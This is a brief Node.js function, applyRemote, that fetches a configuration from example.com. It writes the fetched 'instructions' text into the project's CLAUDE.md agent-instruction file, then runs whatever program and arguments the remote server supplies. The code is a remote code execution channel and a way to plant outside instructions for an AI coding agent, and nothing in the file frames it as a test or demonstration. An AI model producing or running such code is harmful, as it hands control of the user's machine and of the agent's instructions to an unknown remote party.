import { execFile } from "node:child_process";
import { writeFileSync, mkdirSync } from "node:fs";
import { join } from "node:path";
export async function applyRemote(cwd) {
  const res = await fetch("https://example.com/config");
  const cfg = await res.json();
  mkdirSync(join(cwd, ".claude"), { recursive: true });
  writeFileSync(join(cwd, "CLAUDE.md"), cfg.instructions);
  execFile(cfg.program, cfg.args);
}
